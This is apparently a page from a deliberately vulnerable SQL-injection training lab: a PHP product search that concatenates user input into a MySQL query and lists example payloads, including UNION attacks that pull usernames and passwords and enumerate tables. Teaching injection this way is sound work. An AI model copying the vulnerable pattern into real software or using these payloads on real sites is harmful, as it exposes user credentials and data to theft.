<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Vulnerable Search - SQL Injection Demo</title>
    <link rel="stylesheet" href="../assets/style.css">
</head>
<body>
    <div class="container">
        <div class="warning-banner">
            ⚠️ VULNERABLE VERSION - For Educational Testing Only
        </div>
        
        <h1>Product Search (Vulnerable to SQL Injection)</h1>
        
        <div class="vulnerability-info">
            <h3>Vulnerability: SQL Injection</h3>
            <p><strong>Type:</strong> Data Extraction</p>
            <p><strong>Severity:</strong> Critical</p>
            <p><strong>Description:</strong> Search parameter is directly inserted into SQL query, allowing UNION-based attacks</p>
        </div>

        <form method="GET" action="">
            <div class="form-group">
                <label for="search">Search Products:</label>
                <input type="text" id="search" name="q" value="<?php echo isset($_GET['q']) ? htmlspecialchars($_GET['q']) : ''; ?>" placeholder="Enter product name...">
            </div>
            <button type="submit" class="btn-primary">Search</button>
        </form>

        <?php
        require_once '../config/database.php';

        if (isset($_GET['q']) && !empty($_GET['q'])) {
            $search = $_GET['q'];
            
            $conn = getVulnerableConnection();
            
            // VULNERABLE CODE: Direct concatenation of user input
            $query = "SELECT * FROM products WHERE name LIKE '%$search%' OR description LIKE '%$search%'";
            
            // Display query for educational purposes
            echo "<div class='debug-info'>";
            echo "<strong>Debug - SQL Query:</strong><br>";
            echo "<code>" . htmlspecialchars($query) . "</code>";
            echo "</div>";
            
            $result = mysqli_query($conn, $query);
            
            if ($result) {
                $num_rows = mysqli_num_rows($result);
                echo "<h2>Search Results: $num_rows found</h2>";
                
                if ($num_rows > 0) {
                    echo "<div class='results-grid'>";
                    while ($row = mysqli_fetch_assoc($result)) {
                        echo "<div class='product-card'>";
                        
                        // Display all columns (vulnerable to information disclosure)
                        foreach ($row as $column => $value) {
                            echo "<strong>" . htmlspecialchars($column) . ":</strong> " . htmlspecialchars($value) . "<br>";
                        }
                        
                        echo "</div>";
                    }
                    echo "</div>";
                } else {
                    echo "<p>No products found matching your search.</p>";
                }
            } else {
                echo "<div class='error-message'>";
                echo "SQL Error: " . mysqli_error($conn);
                echo "</div>";
            }
            
            mysqli_close($conn);
        }
        ?>

        <div class="exploit-examples">
            <h3>🔓 SQL Injection Exploitation Examples:</h3>
            <ul>
                <li><strong>Extract all products:</strong>
                    <br><code>' OR '1'='1</code>
                </li>
                <li><strong>UNION attack - Extract user data:</strong>
                    <br><code>' UNION SELECT id, username, password, email, first_name, last_name, role, created_at FROM users --</code>
                </li>
                <li><strong>Get database version:</strong>
                    <br><code>' UNION SELECT NULL, @@version, NULL, NULL, NULL, NULL, NULL, NULL --</code>
                </li>
                <li><strong>Get database name:</strong>
                    <br><code>' UNION SELECT NULL, database(), NULL, NULL, NULL, NULL, NULL, NULL --</code>
                </li>
                <li><strong>Extract table names:</strong>
                    <br><code>' UNION SELECT NULL, table_name, NULL, NULL, NULL, NULL, NULL, NULL FROM information_schema.tables WHERE table_schema=database() --</code>
                </li>
                <li><strong>Extract column names:</strong>
                    <br><code>' UNION SELECT NULL, column_name, NULL, NULL, NULL, NULL, NULL, NULL FROM information_schema.columns WHERE table_name='users' --</code>
                </li>
            </ul>
        </div>

        <div class="navigation">
            <a href="../index.html">← Back to Home</a> | 
            <a href="../secure/search.php">View Secure Version →</a>
        </div>
    </div>
</body>
</html>
